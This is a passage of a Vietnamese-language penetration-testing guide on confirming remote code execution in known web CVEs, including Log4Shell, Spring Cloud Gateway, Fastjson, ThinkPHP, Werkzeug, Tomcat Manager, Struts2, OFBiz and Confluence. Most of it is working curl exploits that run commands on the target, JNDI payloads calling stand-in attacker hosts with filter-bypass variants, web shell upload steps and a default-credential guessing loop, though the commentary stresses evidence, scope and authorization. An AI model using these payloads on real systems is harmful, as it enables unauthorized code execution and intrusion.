// Khi không có đầu ra lệnh, callback DNS chỉ chứng minh tương tác tên miền; muốn xác nhận RCE cần liên kết đúng hành vi.
#{T(java.net.InetAddress).getByName('OUTPUT.attacker.oast.site')}
```

Tác động RCE cần đầu ra `id`/`whoami` hoặc chuỗi thực thi được kiểm chứng; callback OAST phải được ghép với đúng phép thử và đánh giá nó chứng minh tới mức nào. Chỉ thấy số 49 chưa đủ kết luận RCE.

### Spring Cloud Gateway, CVE-2022-22947

Nguồn nêu dải 3.0.0–3.0.6/3.1.0 khi actuator `gateway` bị mở.

```bash
curl -s -o /dev/null -w "%{http_code}\n" "https://target.com/actuator/gateway/routes"   # HTTP 200 là tín hiệu endpoint có phản hồi, cần đối chiếu nội dung/quyền.
```

Ví dụ chuỗi SpEL của nguồn:

```bash
# 1. Mẫu route có filter SpEL để kiểm đường đánh giá dữ liệu trong môi trường thử.
curl -s -X POST "https://target.com/actuator/gateway/routes/poc" \
  -H "Content-Type: application/json" -d '{
  "id":"poc","filters":[{"name":"AddResponseHeader","args":{
    "name":"Result",
    "value":"#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(new String[]{\"id\"}).getInputStream()))}"
  }}],"uri":"http://example.com"}'
# 2. Refresh theo luồng mẫu; 3. đối chiếu header Result; 4. dọn route thử đã tạo.
curl -s -X POST "https://target.com/actuator/gateway/refresh"
curl -si "https://target.com/actuator/gateway/routes/poc" | grep -i Result
curl -s -X DELETE "https://target.com/actuator/gateway/routes/poc"
```

### Log4Shell, CVE-2021-44228

Tìm đầu vào Java có thể ghi log: User-Agent, `X-Api-Version`, `Referer`, username, ô tìm kiếm. Dùng chuỗi đánh dấu riêng để ghép callback với đúng điểm nhập.

```bash
# Dùng tương tác DNS/LDAP qua interactsh/Burp Collaborator làm bằng chứng OAST tương ứng.
PAYLOAD='${jndi:ldap://${hostName}.OAST_ID.oast.site/a}'   # ${hostName} là dấu giúp đối chiếu host phát callback theo payload mẫu.
curl -s "https://target.com/" \
  -H "User-Agent: $PAYLOAD" -H "X-Api-Version: $PAYLOAD" -H "Referer: $PAYLOAD"
# Các biến thể khi chuỗi nguyên dạng bị lọc:
# ${${::-j}ndi:${::-l}${::-d}${::-a}${::-p}://x.oast.site/a}
# ${${lower:j}ndi:${lower:l}${lower:d}a${lower:p}://x.oast.site/a}
# Payload jndi:dns trong ví dụ chỉ tạo tín hiệu DNS; không tự xác nhận khả năng chạy mã.
```

Callback kiểm soát được chứng minh máy chủ thực hiện lookup tương ứng; dữ liệu môi trường/hostname có thể làm rõ tác động. Nguồn gợi ý DNS-only là Medium, RCE qua LDAP gadget là Critical; phải chấm theo bằng chứng và scope. Không có callback cũng chưa tự chứng minh đã vá: đầu vào có thể chưa đi tới nơi ghi log.

### Fastjson/Jackson AutoType và JNDI deserialization

API Java đọc JSON có thay đổi hành vi khi thêm `@type`, hoặc trả `autoType is not support`, là dấu hiệu để tìm cơ chế parser; thông báo “not support” cho thấy phép thử bị chặn.

```bash
# Probe DNS qua JdbcRowSetImpl theo kiểu mẫu tới Fastjson 1.2.80 mà nguồn nêu; cần đúng phiên bản, AutoType và SafeMode.
curl -s "https://target.com/api/x" -H "Content-Type: application/json" -d '{
  "@type":"com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName":"ldap://OAST_ID.oast.site/a",
  "autoCommit":true
}'
# Callback gợi đường xử lý AutoType có thể tới đích ngoài; Jackson có cơ chế polymorphic riêng cần kiểm độc lập.
```

Ví dụ máy chủ JNDI thử nghiệm và `dataSourceName` trong nguồn:

```bash
# JNDI-Exploit-Kit/rogue-jndi minh họa dịch vụ LDAP/RMI trong lab; khả năng gadget/RCE phụ thuộc JDK và dependency.
java -jar JNDIExploit.jar -i ATTACKER_IP
# Mẫu dataSourceName trỏ LDAP tới dịch vụ thử trong lab.
```

Nguồn lưu ý từ sau JDK 8u191, chuỗi cần gadget có sẵn trong classpath như BeanFactory/ELProcessor thay cho chỉ nạp codebase từ xa. Chỉ kết luận RCE khi có kết quả thực thi, không chỉ một lỗi parser hoặc callback chưa rõ nghĩa.

### ThinkPHP 5.x, `invokefunction`

Dấu hiệu: ứng dụng PHP, route `?s=`, namespace think trong lỗi và `Set-Cookie: PHPSESSID`. Dải nguồn nêu: 5.0.5–5.0.22 và 5.1.x trước 5.1.31.

```bash
# Ví dụ nhánh 5.0.x: phải đối chiếu đầu ra riêng của phép thử để xác nhận thực thi, không chỉ 200.
curl -s "https://target.com/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1" | grep -i 'php version'

# Ví dụ kiểm thực thi lệnh trên bản 5.0.x chịu ảnh hưởng.
curl -s "https://target.com/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id"

# Biến thể 5.1.x của nguồn theo filter/Request, không cần tiền tố index.php trong mẫu.
curl -s "https://target.com/?s=index/\think\Request/input&filter[]=system&data=id"
curl -s "https://target.com/?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id"
```

Xác nhận bằng đầu ra `id`/`phpinfo()` thực. HTTP 404/200 không có đầu ra lệnh chưa chứng minh khai thác thành công.

### Flask/Werkzeug debug console và PIN

Nhận diện bằng `Server: Werkzeug/...`, traceback tương tác hoặc `/console` hỏi PIN.

```bash
# Nhận diện console debug có tồn tại và ai được truy cập.
curl -s "https://target.com/console" | grep -i 'pin\|werkzeug\|interactive'
# Lỗi 500 có traceback gợi debug, chưa đủ xác nhận được chạy console.
```

Nếu đồng thời có LFI/path traversal, nguồn dùng dữ liệu tệp cục bộ để tái tạo PIN theo cơ chế phiên bản tương ứng:

```bash
# Nếu có LFI, các đầu vào tính PIN trong phiên bản cụ thể có thể bị lộ:
# username: tài khoản chạy app, có thể thấy từ /etc/passwd theo môi trường.
# modname: ví dụ flask.app, phải xác định từ app thực.
# appname: ví dụ Flask.
# Đường app.py có thể có trong traceback.
# MAC của interface và cách đổi sang số thập phân theo thuật toán phiên bản đó.
# machine-id và dữ liệu container/cgroup theo phiên bản thuật toán.
# Đối chiếu thuật toán PIN Werkzeug đúng bản và điều kiện console; không giả định sáu giá trị luôn đủ.
#   __import__('os').popen('id').read()
```

Thực thi mã trong console chứng minh chuỗi debug+PIN; traceback tương tác làm lộ source/biến/env có thể là finding riêng theo chính sách. Trang 500 chung không chứng minh các điều đó.

### Tomcat Manager: thông tin đăng nhập yếu và triển khai WAR/ghi PUT

Dấu hiệu: `Server: Apache-Coyote/1.1`, cookie `JSESSIONID`, `/manager/html` hỏi Basic Auth.

```bash
# Đối chiếu credential manager mẫu/yếu chỉ khi được phép và có giới hạn tốc độ.
for cred in tomcat:tomcat admin:admin tomcat:s3cret admin:tomcat manager:manager tomcat:admin; do
  curl -s -o /dev/null -w "$cred -> %{http_code}\n" -u "$cred" "https://target.com/manager/text/list"
done   # 200 ở trang đúng có thể cho thấy đã vào Manager; cần đối chiếu session/nội dung.
```

**Ví dụ A: triển khai WAR chứa JSP:**

```bash
# Mẫu WAR/JSP phục vụ lab kiểm quyền triển khai; không đưa mã thử vào hệ thật khi chưa được phép.
curl -s -u USER:PASS -T shell.war "https://target.com/manager/text/deploy?path=/poc&update=true"
curl -s "https://target.com/poc/shell.jsp?cmd=id"
```

**Ví dụ B: ghi JSP bằng PUT, CVE-2017-12615, Windows với `readonly=false`:**

```bash
curl -s -X PUT "https://target.com/poc.jsp/" --data-binary @shell.jsp   # Dấu / cuối có thể làm tầng chặn hiểu path khác backend.
curl -s "https://target.com/poc.jsp?cmd=id"
```

Quyền Manager thực sự có thể có tác động cao; RCE cần chứng minh đầu ra lệnh sau triển khai. Chỉ thấy trang Manager nhưng mọi thông tin đăng nhập trả 401/403 chưa phải quyền truy cập.

### Struts2 OGNL, S2-045/S2-046, CVE-2017-5638

Nhận diện .action/.do, stack trace Struts và dấu hiệu OGNL. S2-045 liên quan Jakarta multipart parser xử lý Content-Type.

```bash
# Ví dụ S2-045 dùng header phản hồi riêng để đối chiếu đầu ra lệnh trong lab.
curl -s -D - "https://target.com/index.action" \
  -H "Content-Type: %{(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#ct=#request['struts.valueStack'].context).(#ct.setMemberAccess(#dm)).(#cmd='id').(#p=new java.lang.ProcessBuilder(new java.lang.String[]{'/bin/bash','-c',#cmd})).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}"
```

Cần đầu ra lệnh trong body/header. Không có đầu ra hoặc 403 có thể do bản vá/WAF hoặc sai đường xử lý; không suy một nguyên nhân duy nhất.

### Apache OFBiz, CVE-2023-49070/CVE-2024-45195

Dấu hiệu: `/control/main`, OFBiz trong tiêu đề/header, `/webtools/control/...`. Nguồn nêu trước 18.12.10 cho chuỗi XML-RPC và trước 18.12.16 cho chuỗi vượt quyền view.

```bash
# Kiểm view auth có mở ngoài dự kiến khi thêm override parameter không.
curl -sk "https://target.com/webtools/control/ViewBlogArticle?USERNAME=&PASSWORD=&requirePasswordChange=Y" -o /dev/null -w "%{http_code}\n"
# CVE-2023-49070 theo nguồn liên quan endpoint XML-RPC cũ còn được gắn.
curl -sk -o /dev/null -w "%{http_code}\n" "https://target.com/webtools/control/xmlrpc"
```

Nguồn mô tả tham số `requirePasswordChange=Y`/thông tin đăng nhập rỗng để tiếp cận màn hình xử lý Groovy, rồi nối `ProgramExport` hoặc XML-RPC deserialization. Tham khảo bộ PoC `jakabakos/Apache-OFBiz-Authentication-Bypass` để hiểu tập request; phải xác nhận kết quả lệnh/callback đúng ngữ cảnh. Chỉ thấy trang login hoặc tham số vẫn yêu cầu đăng nhập chưa đủ.

### Confluence/Atlassian OGNL, CVE-2022-26134

Dấu hiệu: `X-Confluence-Request-Time`, base `/wiki`, footer Atlassian. Nguồn mô tả URL namespace bị xử lý như OGNL trước xác thực.

```bash
# Mẫu một request đối chiếu X-Cmd-Response với đầu ra riêng của phép thử thực thi.
curl -sk -D - -o /dev/null "https://target.com/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29.getInputStream%28%29%2C%22utf-8%22%29%29.%28%40com.opensymphony.webwork.ServletActionContext%40getResponse%28%29.setHeader%28%22X-Cmd-Response%22%2C%23a%29%29%7D/"
# Namespace giải mã được thể hiện ở các dòng payload tiếp theo; giữ nguyên cú pháp Java/OGNL.
#   @java.lang.Runtime@getRuntime().exec("id").getInputStream(),"utf-8")).
#   (@com.opensymphony.webwork.ServletActionContext@getResponse().setHeader("X-Cmd-Response",#a))}
# Header X-Cmd-Response có dữ liệu chưa tự đủ: phải khớp đầu ra do phép thử tạo và loại phản chiếu.
```

`X-Cmd-Response` phải chứa đầu ra lệnh thật. Các mốc vá nguồn nêu: 7.4.17, 7.13.7, 7.14.3, 7.15.2, 7.16.4, 7.17.4, 7.18.1; đối chiếu nhánh phiên bản tương ứng. Header không xuất hiện nghĩa là chưa xác nhận, không tự chứng minh đã vá. Nhiều hệ Confluence do nhà cung cấp vận hành nên cần xác định chủ tài nguyên và scope trước khi thử.

### Nối tác động sau khi đã xác nhận

Ví dụ nguồn nêu: heapdump Spring → khóa AWS → quyền cloud; quyền lệnh Tomcat/Confluence/OFBiz → tiếp cận dịch vụ liên quan → kiểm tra SSRF/IDOR. Chỉ mở rộng trong phạm vi cho phép và báo cáo các bước đã chứng minh, không suy tác động cuối từ dấu hiệu đầu.
